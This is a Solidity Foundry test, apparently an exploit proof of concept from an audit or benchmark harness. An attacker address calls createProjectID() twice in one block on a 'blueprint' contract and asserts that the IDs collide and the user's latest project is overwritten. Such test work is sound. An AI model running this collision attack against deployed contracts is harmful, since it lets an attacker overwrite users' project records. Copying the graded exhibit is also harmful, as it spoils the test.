// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_185_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        address attacker = address(0xBEEF);

        vm.prank(attacker);
        (bool ok1, bytes memory ret1) = address(blueprint).call(
            abi.encodeWithSignature("createProjectID()")
        );
        assertTrue(ok1, "first createProjectID failed");
        bytes32 pid1 = abi.decode(ret1, (bytes32));

        // Same block.timestamp, same msg.sender: claimed collision/overwrite.
        vm.prank(attacker);
        (bool ok2, bytes memory ret2) = address(blueprint).call(
            abi.encodeWithSignature("createProjectID()")
        );
        assertTrue(ok2, "second createProjectID in same block reverted; no overwrite");
        bytes32 pid2 = abi.decode(ret2, (bytes32));

        assertEq(pid1, pid2, "project IDs did not collide");
        assertEq(blueprint.getLatestUserProjectID(attacker), pid2, "latest project not overwritten");
    }
}
